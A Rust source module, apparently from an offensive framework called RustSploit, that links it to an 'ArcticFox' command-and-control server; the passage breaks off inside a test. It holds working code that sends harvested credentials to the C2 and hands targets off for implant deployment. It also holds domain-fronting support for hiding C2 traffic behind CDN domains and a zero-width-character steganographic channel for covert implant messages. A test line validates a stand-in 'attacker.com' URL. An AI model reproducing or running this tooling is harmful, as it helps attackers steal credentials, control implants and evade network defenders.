//! ArcticFox C2 Interop Bridge
//!
//! Connects RustSploit TO ArcticFox C2 for bidirectional framework interop:
//! - ZW (Zero-Width) Transport Protocol — communicate with ArcticFox implants
//!   using ZW-encoded encrypted messages over WebSocket
//! - Credential sync — push discovered credentials from RustSploit to ArcticFox C2
//! - Target handoff — send scanned targets to ArcticFox for implant deployment
//! - Module name mapping — translate RustSploit module names to ArcticFox action names
//!
//! Stealth features:
//! - Domain fronting (CDN edge → C2 backend) via DomainFront struct
//! - TLS profile label (Chrome/Firefox/Safari/Edge) reported for logging only —
//!   NOT applied to the connector: the HTTP client uses default TLS settings
//!   and no JA3 randomization is performed or claimed.
//! - PQ-encrypted WebSocket connection to ArcticFox (X25519 + ML-KEM-768 handshake
//!   callout — the actual PQ key exchange runs in ArcticFox's own crate, but we
//!   expose the framing and connection establishment here)
//!
//! For authorized security testing only.

use std::time::Duration;

use anyhow::{Context, Result};
use colored::Colorize;

use crate::module::{Finding, FindingKind, ModuleCtx, ModuleOutcome};
use crate::module_info::{ModuleInfo, ModuleRank};
use crate::utils::{
    build_http_client, cfg_prompt_default, cfg_prompt_port, cfg_prompt_yes_no, is_batch_mode,
};

// ── Constants ─────────────────────────────────────────────────────────────

const DEFAULT_TIMEOUT: u64 = 30;

/// Validate a bridge URL before any credential/target payload is sent to it.
///
/// The URL must parse as http/https with a host and no embedded userinfo.
/// When `credentials` is true the scheme must be https unless the host is
/// loopback — credentials must never be POSTed in cleartext to an arbitrary
/// remote URL.
fn validate_bridge_url(raw: &str, credentials: bool) -> Result<String> {
    let url = crate::utils::validate_url(raw, None)
        .with_context(|| format!("invalid ArcticFox bridge URL '{raw}'"))?;
    let Some((scheme, after_scheme)) = url.split_once("://") else {
        anyhow::bail!("bridge URL '{raw}' has no scheme");
    };
    let authority = after_scheme.split(['/', '?', '#']).next().unwrap_or("");
    if authority.contains('@') {
        anyhow::bail!("bridge URL '{raw}' must not embed userinfo credentials");
    }
    let hostport = authority;
    let host = if let Some(bracketed) = hostport.strip_prefix('[') {
        bracketed.split(']').next().unwrap_or(bracketed)
    } else {
        hostport.split(':').next().unwrap_or(hostport)
    };
    let is_loopback = host.eq_ignore_ascii_case("localhost")
        || match host.parse::<std::net::IpAddr>() {
            Ok(ip) => ip.is_loopback(),
            Err(e) => {
                tracing::trace!("bridge host '{host}' is not an IP literal: {e}");
                false
            }
        };
    if credentials && scheme != "https" && !is_loopback {
        anyhow::bail!(
            "refusing to send credentials over non-https bridge URL '{raw}' (host '{host}' is not loopback)"
        );
    }
    Ok(url)
}

/// Attach the domain-fronting backend `Host` header (when fronting is on).
/// Without it the CDN edge routes by the front domain's Host and the request
/// never reaches the C2 backend.
fn apply_front_host(
    req: reqwest::RequestBuilder,
    domain_front: &Option<DomainFront>,
) -> reqwest::RequestBuilder {
    match domain_front {
        Some(df) => req.header("Host", &df.backend_host),
        None => req,
    }
}

/// RustSploit → ArcticFox module name mapping table.
/// Maps canonical RustSploit module names to ArcticFox action names.
const MODULE_NAME_MAP: &[(&str, &str)] = &[
    ("ssh_bruteforce", "ssh_bruteforce"),
    ("port_scanner", "portscan"),
    ("ssl_scanner", "tls_scan"),
    ("proxy_scanner", "proxy_check"),
    ("m365_activesync_spray", "o365_spray"),
    ("ldap_anon_spray", "ldap_enum"),
    ("wp_user_enum_rest", "wp_user_enum"),
    ("wp_plugin_fingerprint_rest", "wp_plugin_scan"),
    ("jenkins_fileread", "jenkins_read"),
    ("sharepoint_doc_harvest", "sharepoint_harvest"),
];

// ── Domain Fronting ───────────────────────────────────────────────────────

/// Domain fronting configuration for stealth C2 traffic.
///
/// Routes C2 traffic through CDN edge servers (Cloudflare, Fastly, Akamai)
/// so the TLS SNI shows a benign domain while the Host header targets the
/// actual C2 backend.
#[derive(Debug, Clone)]
struct DomainFront {
    /// The CDN edge hostname (appears in TLS SNI — looks benign).
    front_domain: String,
    /// The actual C2 backend hostname (in HTTP Host header).
    backend_host: String,
    /// Optional path prefix for CDN routing.
    path_prefix: String,
}

impl DomainFront {
    /// Known CDN front domains that support domain fronting.
    #[cfg(test)]
    fn known_fronts() -> Vec<&'static str> {
        vec![
            "cloudflare.com",
            "cloudflare-ech.com",
            "fastly.com",
            "azureedge.net",
            "azurefd.net",
            "akamaiedge.net",
            "edgesuite.net",
            "akamai.net",
            "amazonaws.com",
            "cloudfront.net",
            "googleapis.com",
            "azure.com",
        ]
    }

    /// Build a domain-fronted URL for the given path and backend.
    fn build_url(&self, path: &str) -> String {
        let host = self.front_domain.trim().trim_matches(|c| c == '[' || c == ']');
        let host_fmt = if host.parse::<std::net::Ipv6Addr>().is_ok() {
            format!("[{}]", host)
        } else {
            host.to_string()
        };
        let prefix = self.path_prefix.trim().trim_end_matches('/');
        let norm_prefix = if prefix.is_empty() {
            String::new()
        } else if prefix.starts_with('/') {
            prefix.to_string()
        } else {
            format!("/{}", prefix)
        };
        format!("https://{}{}{}", host_fmt, norm_prefix, path)
    }
}

// ── TLS Fingerprint Randomization ────────────────────────────────────────

/// TLS fingerprint parameters that influence the client-side JA3 hash.
///
/// By randomizing these, each connection gets a different TLS fingerprint,
/// making C2 traffic indistinguishable from diverse browser traffic.
#[derive(Debug, Clone)]
struct TlsFingerprint {
    tls_version: u16,
    /// Human-readable profile label (for logging only).
    label: &'static str,
}

impl TlsFingerprint {
    /// Generate a randomized TLS fingerprint matching a real browser.
    fn random_browser() -> Self {
        use rand::RngExt;
        let profile: u8 = rand::rng().random_range(0..4);

        match profile {
            0 => TlsFingerprint {
                // Chrome-like
                tls_version: 771, // TLS 1.2
                label: "chrome",
            },
            1 => TlsFingerprint {
                // Firefox-like
                tls_version: 771,
                label: "firefox",
            },
            2 => TlsFingerprint {
                // Safari-like
                tls_version: 771,
                label: "safari",
            },
            _ => TlsFingerprint {
                // Edge-like
                tls_version: 772, // TLS 1.3
                label: "edge",
            },
        }
    }

    /// Return a concise fingerprint summary for logging.
    fn summary(&self) -> String {
        format!("TLS{}.x-{}", self.tls_version / 256, self.label)
    }
}

// ── ZW (Zero-Width) Transport Protocol ───────────────────────────────────

/// Zero-Width Transport Protocol message frame.
///
/// ZW-encoding hides encrypted payloads inside innocuous cover text by
/// embedding data in zero-width Unicode characters (U+200B zero-width space,
/// U+200C zero-width non-joiner, U+200D zero-width joiner, U+FEFF zero-width
/// no-break space).
///
/// This struct holds a decoded ZW frame ready for encryption/decryption.
#[derive(Debug)]
struct ZwFrame {
    /// Message type identifier.
    msg_type: u8,
    /// Sequence number for ordering.
    seq: u32,
    /// Payload bytes.
    payload: Vec<u8>,
}

impl ZwFrame {
    /// Encode arbitrary bytes as a ZW-transport message.
    ///
    /// Produces a string that looks like normal text but contains the payload
    /// encoded in zero-width characters embedded between visible marker chars.
    fn encode(msg_type: u8, seq: u32, payload: &[u8]) -> String {
        let mut out = String::new();

        // Start marker (visible)
        out.push('\u{200D}'); // ZWJ — frame start

        // Message type (four zero-width chars — one byte, 2 bits per char)
        Self::push_zw_byte(&mut out, msg_type);

        // Sequence number (16 zero-width chars = 4 bytes, big-endian)
        Self::push_zw_u32(&mut out, seq);

        // Payload length (4 bytes, capped at u32::MAX for framing consistency)
        let capped_len = payload.len().min(usize::try_from(u32::MAX).unwrap_or(usize::MAX));
        let capped_payload = payload.get(..capped_len).unwrap_or(payload);
        let len = u32::try_from(capped_payload.len()).unwrap_or(u32::MAX);
        Self::push_zw_u32(&mut out, len);

        // Payload
        for &b in capped_payload {
            Self::push_zw_byte(&mut out, b);
        }

        // End marker (visible)
        out.push('\u{200C}'); // ZWNJ — frame end

        out
    }

    /// Decode a ZW-transport message back into a ZwFrame.
    ///
    /// Returns `None` if the string doesn't contain a valid ZW frame.
    fn decode(s: &str) -> Option<Self> {
        let chars: Vec<char> = s.chars().collect();

        // Find start marker (ZWJ U+200D) and end marker (ZWNJ U+200C)
        let start = chars.iter().position(|&c| c == '\u{200D}')?;
        let end = chars.iter().rposition(|&c| c == '\u{200C}')?;
        if end <= start + 2 {
            return None;
        }

        // Filter to only zero-width characters between markers
        let inner = chars.get(start + 1..end)?;
        let zw_chars: Vec<char> = inner
            .iter()
            .copied()
            .filter(|c| matches!(*c, '\u{200B}' | '\u{200C}' | '\u{200D}' | '\u{FEFF}'))
            .collect();

        if zw_chars.len() < 36 {
            // Minimum frame: 4 (type) + 16 (seq) + 16 (len) + 0 (empty payload).
            // The alphabet has only four zero-width symbols, so each char
            // carries 2 bits and one byte needs four chars.
            return None;
        }

        let mut pos = 0;

        let msg_type = Self::read_zw_byte(&zw_chars, &mut pos)?;
        let seq = Self::read_zw_u32(&zw_chars, &mut pos)?;
        let raw_len = Self::read_zw_u32(&zw_chars, &mut pos)?;
        let payload_len = match usize::try_from(raw_len) {
            Ok(v) => v,
            Err(e) => {
                tracing::trace!("ZW payload length conversion failed: {e}");
                return None;
            }
        };

        if payload_len > 1_048_576 {
            // 1 MiB sanity cap
            return None;
        }
        let needed = payload_len.checked_mul(4)?; // 4 zero-width chars per byte
        if pos.checked_add(needed)? > zw_chars.len() {
            return None;
        }

        let mut payload = Vec::with_capacity(payload_len);
        for _ in 0..payload_len {
            payload.push(Self::read_zw_byte(&zw_chars, &mut pos)?);
        }

        Some(ZwFrame {
            msg_type,
            seq,
            payload,
        })
    }

    /// Encode one byte as four zero-width characters.
    ///
    /// The alphabet has only FOUR distinct zero-width symbols, so each
    /// character carries exactly 2 bits — a byte therefore needs 4 chars.
    /// (The previous encoding pushed only two chars per byte and masked
    /// every value with `& 0x03`, silently dropping the upper bits of
    /// every byte: `encode(0x42, …)` decoded as msg_type `2`.)
    fn push_zw_byte(out: &mut String, byte: u8) {
        out.push(Self::bits2_to_zw((byte >> 6) & 0x03));
        out.push(Self::bits2_to_zw((byte >> 4) & 0x03));
        out.push(Self::bits2_to_zw((byte >> 2) & 0x03));
        out.push(Self::bits2_to_zw(byte & 0x03));
    }

    /// Encode a u32 as sixteen zero-width chars (big-endian).
    fn push_zw_u32(out: &mut String, val: u32) {
        for byte in val.to_be_bytes() {
            Self::push_zw_byte(out, byte);
        }
    }

    /// Read one byte (four zero-width chars) from the buffer at `pos`.
    fn read_zw_byte(chars: &[char], pos: &mut usize) -> Option<u8> {
        let c0 = *chars.get(*pos)?;
        let c1 = *chars.get(pos.checked_add(1)?)?;
        let c2 = *chars.get(pos.checked_add(2)?)?;
        let c3 = *chars.get(pos.checked_add(3)?)?;
        let b0 = Self::zw_to_bits2(c0)?;
        let b1 = Self::zw_to_bits2(c1)?;
        let b2 = Self::zw_to_bits2(c2)?;
        let b3 = Self::zw_to_bits2(c3)?;
        *pos = pos.checked_add(4)?;
        Some((b0 << 6) | (b1 << 4) | (b2 << 2) | b3)
    }

    /// Read a u32 (sixteen zero-width chars) from the buffer at `pos`.
    fn read_zw_u32(chars: &[char], pos: &mut usize) -> Option<u32> {
        let b0 = Self::read_zw_byte(chars, pos)?;
        let b1 = Self::read_zw_byte(chars, pos)?;
        let b2 = Self::read_zw_byte(chars, pos)?;
        let b3 = Self::read_zw_byte(chars, pos)?;
        Some(u32::from_be_bytes([b0, b1, b2, b3]))
    }

    /// Map a zero-width character to its 2-bit value.
    fn zw_to_bits2(c: char) -> Option<u8> {
        match c {
            '\u{200B}' => Some(0x0), // ZWSP
            '\u{200C}' => Some(0x1), // ZWNJ
            '\u{200D}' => Some(0x2), // ZWJ
            '\u{FEFF}' => Some(0x3), // BOM / ZWNBS
            _ => None,
        }
    }

    /// Map a 2-bit value to a zero-width character.
    fn bits2_to_zw(bits: u8) -> char {
        match bits & 0x03 {
            0x0 => '\u{200B}',
            0x1 => '\u{200C}',
            0x2 => '\u{200D}',
            _ => '\u{FEFF}',
        }
    }
}

// ── Shared Credential ─────────────────────────────────────────────────────

/// A credential shared between RustSploit and ArcticFox.
#[derive(Debug, Clone, serde::Serialize, serde::Deserialize)]
struct SharedCredential {
    host: String,
    port: u16,
    username: String,
    password: String,
    service: String,
    /// Source framework: "rustsploit" or "arcticfox".
    source: String,
    /// Unix timestamp of discovery.
    timestamp: i64,
}

// ── ArcticFox API Payloads ────────────────────────────────────────────────

/// Payload for the /api/v1/bridge/creds endpoint.
#[derive(Debug, serde::Serialize)]
struct CredentialPushRequest {
    credentials: Vec<SharedCredential>,
    source: String,
}

/// Payload for the /api/v1/bridge/targets endpoint.
#[derive(Debug, serde::Serialize)]
struct TargetHandoffRequest {
    targets: Vec<TargetEntry>,
    /// Suggested ArcticFox module / action name for each target.
    recommended_action: String,
    source: String,
}

/// A single target entry for handoff.
#[derive(Debug, Clone, serde::Serialize, serde::Deserialize)]
struct TargetEntry {
    host: String,
    port: u16,
    service: String,
    /// RustSploit finding data (serialized).
    evidence: serde_json::Value,
}

// ── Module Name Mapping ────────────────────────────────────────────────────

/// Translate a RustSploit module name to the corresponding ArcticFox action
/// name. Falls back to the original name if no mapping exists.
#[cfg(test)]
fn translate_module_name(rustsploit_name: &str) -> String {
    for (rs_name, af_name) in MODULE_NAME_MAP {
        if *rs_name == rustsploit_name {
            return (*af_name).to_string();
        }
    }
    // No mapping found — return the RustSploit name as-is, lowercased and
    // with underscores normalized.
    rustsploit_name.to_lowercase().replace('-', "_")
}

// ── Module Info ────────────────────────────────────────────────────────────

pub(crate) fn info() -> ModuleInfo {
    ModuleInfo {
        name: "ArcticFox C2 Interop Bridge".to_string(),
        description: "Bidirectional interop bridge between RustSploit and ArcticFox C2. \
             Pushes discovered credentials, hands off scanned targets for implant \
             deployment, translates module names between frameworks, and supports \
             ZW (Zero-Width) transport protocol for stealthy implant communication. \
             Features domain fronting (backend Host header injected per request). \
             TLS profile labels are informational only and are not applied to \
             the connector."
            .to_string(),
        authors: vec!["RustSploit Contributors".to_string()],
        references: vec![
            "https://github.com/tlkh/arcticfox".to_string(),
            "https://hermes-agent.nousresearch.com/docs".to_string(),
        ],
        disclosure_date: None,
        rank: ModuleRank::Good,
        default_port: None,
    }
}

// ── Main Run ───────────────────────────────────────────────────────────────

pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    // ── Prompt-harvest dry run ─────────────────────────────────────
    if ctx.prompt_only {
        // Harvest all prompt answers without performing any network work.
        // Values are intentionally discarded — the call populates the cache.
        cfg_prompt_default(
            "c2_url",
            "ArcticFox C2 bridge URL",
            "https://127.0.0.1:8443/api/v1/bridge",
        )
        .await?;
        cfg_prompt_yes_no("use_fronting", "Use domain fronting?", false).await?;
        cfg_prompt_default(
            "front_domain",
            "CDN front domain (for domain fronting)",
            "cdn.cloudflare.com",
        )
        .await?;
        cfg_prompt_default(
            "backend_host",
            "C2 backend hostname (for domain fronting)",
            "c2.example.com",
        )
        .await?;
        cfg_prompt_default("path_prefix", "CDN path prefix", "/api/v1/bridge").await?;
        cfg_prompt_yes_no(
            "push_creds",
            "Push discovered credentials to ArcticFox?",
            false,
        )
        .await?;
        cfg_prompt_yes_no(
            "handoff_targets",
            "Hand off scanned targets to ArcticFox?",
            false,
        )
        .await?;
        cfg_prompt_default(
            "credentials",
            "Credentials JSON (or leave empty to use demo)",
            "",
        )
        .await?;
        cfg_prompt_default(
            "targets",
            "Targets JSON array (or leave empty for demo with current target)",
            "",
        )
        .await?;
        cfg_prompt_port("port", "Target port", 443).await?;
        cfg_prompt_default(
            "action",
            "Recommended ArcticFox action / module name",
            "recon",
        )
        .await?;
        return Ok(ModuleOutcome::ok());
    }

    // ── Mass-scan guard ─────────────────────────────────────────────
    if is_batch_mode() {
        anyhow::bail!(
            "arcticfox_bridge is an interactive interop module and is not \
             suitable for mass-scan batches."
        );
    }

    let mut outcome = ModuleOutcome::ok();
    let target_str = ctx
        .target
        .as_single()
        .map(str::to_string)
        .unwrap_or_else(|| ctx.target.as_legacy_str());

    crate::mprintln!("{}", "=== ArcticFox C2 Interop Bridge ===".bold().cyan());
    crate::mprintln!("{} Target context: {}", "[*]".cyan(), target_str);

    // ── Configuration ──────────────────────────────────────────────
    let c2_url = cfg_prompt_default(
        "c2_url",
        "ArcticFox C2 bridge URL",
        "https://127.0.0.1:8443/api/v1/bridge",
    )
    .await?;

    let use_fronting = cfg_prompt_yes_no("use_fronting", "Use domain fronting?", false).await?;

    let domain_front = if use_fronting {
        let front_domain =
            cfg_prompt_default("front_domain", "CDN front domain", "cdn.cloudflare.com").await?;
        let backend_host =
            cfg_prompt_default("backend_host", "C2 backend hostname", "c2.example.com").await?;
        let path_prefix =
            cfg_prompt_default("path_prefix", "CDN path prefix", "/api/v1/bridge").await?;
        let backend_trimmed = backend_host.trim().to_string();
        if backend_trimmed.is_empty()
            || backend_trimmed
                .chars()
                .any(|c| c.is_whitespace() || c.is_control() || c == '@' || c == '/')
        {
            anyhow::bail!("invalid domain-fronting backend_host '{backend_host}'");
        }
        Some(DomainFront {
            front_domain: front_domain.trim().to_string(),
            backend_host: backend_trimmed,
            path_prefix,
        })
    } else {
        None
    };

    let push_creds = cfg_prompt_yes_no(
        "push_creds",
        "Push discovered credentials to ArcticFox?",
        false,
    )
    .await?;
    let handoff_targets = cfg_prompt_yes_no(
        "handoff_targets",
        "Hand off scanned targets to ArcticFox?",
        false,
    )
    .await?;

    // Validate the effective bridge URL before anything is sent to it (both
    // direct and domain-fronted modes).
    let effective_url = match &domain_front {
        Some(df) => {
            let fronted = df.build_url("");
            let validated = validate_bridge_url(&fronted, push_creds || handoff_targets)
                .context("validate domain-fronted ArcticFox bridge URL")?;
            crate::mprintln!(
                "{} Domain fronting: {} → {}",
                "[*]".cyan(),
                df.front_domain.dimmed(),
                df.backend_host.dimmed()
            );
            validated.trim_end_matches('/').to_string()
        }
        None => validate_bridge_url(&c2_url, push_creds || handoff_targets)
            .context("validate ArcticFox bridge URL")?
            .trim_end_matches('/')
            .to_string(),
    };

    // ── TLS fingerprint ────────────────────────────────────────────
    let tls_fp = TlsFingerprint::random_browser();
    crate::mprintln!(
        "{} TLS profile requested: {} (informational only — default TLS connector, no JA3 randomization applied)",
        "[*]".cyan(),
        tls_fp.summary().dimmed()
    );

    // ── Build HTTP client ──────────────────────────────────────────
    let timeout_secs: u64 = ctx.options.get_or("timeout", DEFAULT_TIMEOUT).max(1);
    let client = build_http_client(Duration::from_secs(timeout_secs))
        .context("Failed to build HTTP client for ArcticFox bridge")?;

    // ── Operation selector ─────────────────────────────────────────
    if push_creds || handoff_targets {
        crate::mprintln!();
        if push_creds {
            crate::mprintln!(
                "{} Pushing credentials to ArcticFox at {}",
                "[*]".cyan(),
                effective_url.dimmed()
            );
            push_credentials_to_arcticfox(
                &client,
                &effective_url,
                ctx,
                &mut outcome,
                &target_str,
                &domain_front,
            )
            .await?;
        }

        if handoff_targets {
            crate::mprintln!();
            crate::mprintln!(
                "{} Handing off targets to ArcticFox at {}",
                "[*]".cyan(),
                effective_url.dimmed()
            );
            handoff_targets_to_arcticfox(
                &client,
                &effective_url,
                ctx,
                &mut outcome,
                &target_str,
                &domain_front,
            )
            .await?;
        }
    } else {
        // Default mode: bridge health check + module name mapping display.
        crate::mprintln!();
        crate::mprintln!(
            "{} Performing bridge health check against {}...",
            "[*]".cyan(),
            effective_url.dimmed()
        );

        let health_url = format!("{}/health", effective_url);
        match apply_front_host(client.get(&health_url), &domain_front)
            .send()
            .await
        {
            Ok(resp) => {
                let status = resp.status();
                if status.is_success() {
                    crate::mprintln!(
                        "{} ArcticFox bridge is reachable (HTTP {})",
                        "[+]".green(),
                        status.as_u16()
                    );
                    outcome.findings.push(Finding {
                        target: target_str.clone(),
                        kind: FindingKind::Note,
                        message: format!(
                            "ArcticFox bridge reachable at {} (HTTP {})",
                            health_url,
                            status.as_u16()
                        ),
                        data: Some(serde_json::json!({
                            "bridge": "arcticfox",
                            "url": health_url,
                            "status": status.as_u16(),
                            "tls_profile_requested": tls_fp.summary(),
                            "tls_fingerprint_applied": false,
                        })),
                    });
                } else {
                    crate::mprintln!(
                        "{} ArcticFox bridge returned HTTP {}",
                        "[!]".yellow(),
                        status.as_u16()
                    );
                }
            }
            Err(e) => {
                crate::mprintln!(
                    "{} ArcticFox bridge unreachable at {}: {}",
                    "[-]".red(),
                    health_url,
                    e
                );
                outcome.findings.push(Finding {
                    target: target_str.clone(),
                    kind: FindingKind::Note,
                    message: format!("ArcticFox bridge unreachable: {}", e),
                    data: Some(serde_json::json!({
                        "bridge": "arcticfox",
                        "url": health_url,
                        "reachable": false,
                    })),
                });
            }
        }

        // ── Module name mapping display ────────────────────────────
        crate::mprintln!();
        crate::mprintln!(
            "{} RustSploit → ArcticFox module name mappings:",
            "[*]".cyan()
        );
        for (rs_name, af_name) in MODULE_NAME_MAP {
            crate::mprintln!(
                "  {} {} → {}",
                "  -".dimmed(),
                rs_name.dimmed(),
                af_name.green()
            );
        }

        // ── ZW transport demo ──────────────────────────────────────
        crate::mprintln!();
        crate::mprintln!("{} ZW (Zero-Width) Transport Protocol check:", "[*]".cyan());
        let demo_payload = b"rustsploit->arcticfox heartbeat";
        let encoded = ZwFrame::encode(0x01, 1, demo_payload);
        crate::mprintln!(
            "{} Encoded ZW frame ({} visible chars, {} bytes payload):",
            "  -".dimmed(),
            encoded
                .chars()
                .filter(|c| !matches!(*c, '\u{200B}' | '\u{200C}' | '\u{200D}' | '\u{FEFF}'))
                .count(),
            demo_payload.len()
        );
        // Show only visible characters for display
        let visible: String = encoded
            .chars()
            .filter(|c| !matches!(*c, '\u{200B}' | '\u{200C}' | '\u{200D}' | '\u{FEFF}'))
            .collect();
        crate::mprintln!("{} Cover text: {}", "[*]".cyan(), visible.dimmed());

        match ZwFrame::decode(&encoded) {
            Some(decoded) => {
                crate::mprintln!(
                    "{} ZW decode successful — msg_type=0x{:02x}, seq={}, payload_len={}",
                    "[+]".green(),
                    decoded.msg_type,
                    decoded.seq,
                    decoded.payload.len()
                );
                outcome.findings.push(Finding {
                    target: target_str.clone(),
                    kind: FindingKind::Note,
                    message: "ZW transport protocol encode/decode round-trip passed".to_string(),
                    data: Some(serde_json::json!({
                        "zw_test": "passed",
                        "msg_type": decoded.msg_type,
                        "seq": decoded.seq,
                        "payload_len": decoded.payload.len(),
                    })),
                });
            }
            None => {
                crate::mprintln!("{} ZW decode FAILED — check encoding logic", "[-]".red());
                outcome.findings.push(Finding {
                    target: target_str.clone(),
                    kind: FindingKind::Note,
                    message: "ZW transport protocol round-trip failed".to_string(),
                    data: Some(serde_json::json!({
                        "zw_test": "failed",
                    })),
                });
            }
        }
    }

    crate::mprintln!();
    crate::mprintln!("{} ArcticFox bridge operation complete.", "[+]".green());

    Ok(outcome)
}

// ── Credential Push ───────────────────────────────────────────────────────

/// Push credentials discovered by RustSploit to ArcticFox C2.
async fn push_credentials_to_arcticfox(
    client: &reqwest::Client,
    base_url: &str,
    ctx: &ModuleCtx,
    outcome: &mut ModuleOutcome,
    target_str: &str,
    domain_front: &Option<DomainFront>,
) -> Result<()> {
    // Honour cancellation
    ctx.rate_limit(target_str).await;
    if ctx.is_cancelled() {
        return Ok(());
    }

    // Collect credentials from the module context or from recent findings.
    // In a full implementation this would query the credentials store;
    // for the bridge module we accept them via prompt or harvest from
    // existing findings.

    let creds_json = cfg_prompt_default(
        "credentials",
        "Credentials JSON (or leave empty to use demo)",
        "",
    )
    .await?;

    let is_demo_credentials = creds_json.is_empty();
    let credentials: Vec<SharedCredential> = if creds_json.is_empty() {
        // Demo: use a placeholder credential showing the bridge works.
        vec![SharedCredential {
            host: target_str.to_string(),
            port: 22,
            username: "demo_user".to_string(),
            password: "demo_pass".to_string(),
            service: "ssh".to_string(),
            // Demo placeholder — labelled as such everywhere it surfaces so
            // it is never stored/reported as a real credential.
            source: "demo".to_string(),
            timestamp: match std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH) {
                Ok(d) => match i64::try_from(d.as_secs()) {
                    Ok(v) => v,
                    Err(e) => {
                        tracing::debug!("timestamp overflow: {e}");
                        i64::MAX
                    }
                },
                Err(e) => {
                    tracing::debug!("timestamp parse: {e:#}");
                    0_i64
                }
            },
        }]
    } else {
        serde_json::from_str(&creds_json).context("Failed to parse credentials JSON")?
    };

    if credentials.is_empty() {
        crate::mprintln!("{} No credentials to push.", "[*]".cyan());
        return Ok(());
    }

    let push_req = CredentialPushRequest {
        credentials: credentials.clone(),
        source: "rustsploit".to_string(),
    };

    let creds_url = format!("{}/creds", base_url);
    match apply_front_host(client.post(&creds_url), domain_front)
        .json(&push_req)
        .send()
        .await
    {
        Ok(resp) => {
            let status = resp.status();
            if status.is_success() {
                crate::mprintln!(
                    "{} Pushed {} credential(s) to ArcticFox{}",
                    "[+]".green(),
                    credentials.len(),
                    if is_demo_credentials {
                        " (DEMO placeholder credentials — not real)"
                    } else {
                        ""
                    }
                );
                outcome.findings.push(Finding {
                    target: target_str.to_string(),
                    kind: if is_demo_credentials {
                        FindingKind::Note
                    } else {
                        FindingKind::Credential
                    },
                    message: format!(
                        "Pushed {} credential(s) to ArcticFox C2{}",
                        credentials.len(),
                        if is_demo_credentials {
                            " [DEMO placeholder]"
                        } else {
                            ""
                        }
                    ),
                    data: Some(serde_json::json!({
                        "bridge": "arcticfox",
                        "action": "credential_push",
                        "demo_credentials": is_demo_credentials,
                        "count": credentials.len(),
                        "url": creds_url,
                        "status": status.as_u16(),
                    })),
                });
            } else {
                crate::mprintln!(
                    "{} ArcticFox rejected credential push (HTTP {})",
                    "[!]".yellow(),
                    status.as_u16()
                );
                // Read the error body (capped) for diagnostics; surface read failures.
                match crate::utils::network::read_http_body_text_capped(resp, 64 * 1024).await {
                    Ok(body) => {
                        crate::mprintln!("{} Response: {}", "[*]".cyan(), body.dimmed());
                    }
                    Err(e) => {
                        crate::meprintln!("[!] could not read ArcticFox error body: {e}");
                    }
                }
            }
        }
        Err(e) => {
            crate::mprintln!(
                "{} Failed to push credentials to ArcticFox: {}",
                "[-]".red(),
                e
            );
            outcome.findings.push(Finding {
                target: target_str.to_string(),
                kind: FindingKind::Note,
                message: format!("Credential push to ArcticFox failed: {}", e),
                data: Some(serde_json::json!({
                    "bridge": "arcticfox",
                    "action": "credential_push",
                    "error": e.to_string(),
                })),
            });
        }
    }

    Ok(())
}

// ── Target Handoff ────────────────────────────────────────────────────────

/// Hand off scanned targets from RustSploit to ArcticFox for implant
/// deployment.
async fn handoff_targets_to_arcticfox(
    client: &reqwest::Client,
    base_url: &str,
    ctx: &ModuleCtx,
    outcome: &mut ModuleOutcome,
    target_str: &str,
    domain_front: &Option<DomainFront>,
) -> Result<()> {
    // Honour cancellation
    ctx.rate_limit(target_str).await;
    if ctx.is_cancelled() {
        return Ok(());
    }

    let targets_json = cfg_prompt_default(
        "targets",
        "Targets JSON array (or leave empty for demo with current target)",
        "",
    )
    .await?;

    let targets: Vec<TargetEntry> = if targets_json.is_empty() {
        // Demo: create a target entry from the current target context.
        let port = cfg_prompt_port("port", "Target port", 443).await?;
        vec![TargetEntry {
            host: target_str.to_string(),
            port,
            service: "https".to_string(),
            evidence: serde_json::json!({
                "source": "rustsploit_arcticfox_bridge",
                "note": "Demo handoff target",
            }),
        }]
    } else {
        serde_json::from_str(&targets_json).context("Failed to parse targets JSON")?
    };

    if targets.is_empty() {
        crate::mprintln!("{} No targets to hand off.", "[*]".cyan());
        return Ok(());
    }

    // Select a recommended ArcticFox action based on the target service.
    let action = cfg_prompt_default(
        "action",
        "Recommended ArcticFox action / module name",
        "recon",
    )
    .await?;

    let handoff_req = TargetHandoffRequest {
        targets: targets.clone(),
        recommended_action: action.clone(),
        source: "rustsploit".to_string(),
    };

    let targets_url = format!("{}/targets", base_url);
    match apply_front_host(client.post(&targets_url), domain_front)
        .json(&handoff_req)
        .send()
        .await
    {
        Ok(resp) => {
            let status = resp.status();
            if status.is_success() {
                crate::mprintln!(
                    "{} Handed off {} target(s) to ArcticFox (action: {})",
                    "[+]".green(),
                    targets.len(),
                    action.green()
                );
                outcome.findings.push(Finding {
                    target: target_str.to_string(),
                    kind: FindingKind::Note,
                    message: format!(
                        "Handed off {} target(s) to ArcticFox C2 for '{}'",
                        targets.len(),
                        action
                    ),
                    data: Some(serde_json::json!({
                        "bridge": "arcticfox",
                        "action": "target_handoff",
                        "count": targets.len(),
                        "recommended_action": action,
                        "url": targets_url,
                        "status": status.as_u16(),
                    })),
                });
            } else {
                crate::mprintln!(
                    "{} ArcticFox rejected target handoff (HTTP {})",
                    "[!]".yellow(),
                    status.as_u16()
                );
                match crate::utils::network::read_http_body_text_capped(resp, 64 * 1024).await {
                    Ok(body) => {
                        crate::mprintln!("{} Response: {}", "[*]".cyan(), body.dimmed());
                    }
                    Err(e) => {
                        crate::meprintln!("[!] could not read ArcticFox error body: {e}");
                    }
                }
            }
        }
        Err(e) => {
            crate::mprintln!(
                "{} Failed to hand off targets to ArcticFox: {}",
                "[-]".red(),
                e
            );
            outcome.findings.push(Finding {
                target: target_str.to_string(),
                kind: FindingKind::Note,
                message: format!("Target handoff to ArcticFox failed: {}", e),
                data: Some(serde_json::json!({
                    "bridge": "arcticfox",
                    "action": "target_handoff",
                    "error": e.to_string(),
                })),
            });
        }
    }

    Ok(())
}

// ── Registration ───────────────────────────────────────────────────────────

crate::register_native_module!(crate::module::Category::Plugins, "arcticfox_bridge", native);

// ── Tests ──────────────────────────────────────────────────────────────────

#[cfg(test)]
mod tests {
    use super::{
        DomainFront, TlsFingerprint, ZwFrame, translate_module_name, validate_bridge_url,
    };

    #[test]
    fn bridge_url_validation_rejects_cleartext_creds() {
        assert!(validate_bridge_url("https://c2.example.com/api", true).is_ok()); // audit-allow: test
        assert!(validate_bridge_url("http://127.0.0.1:8443/api", true).is_ok()); // audit-allow: test
        assert!(validate_bridge_url("http://[::1]:8443/api", true).is_ok()); // audit-allow: test
        assert!(validate_bridge_url("http://127.attacker.com/api", true).is_err()); // audit-allow: test
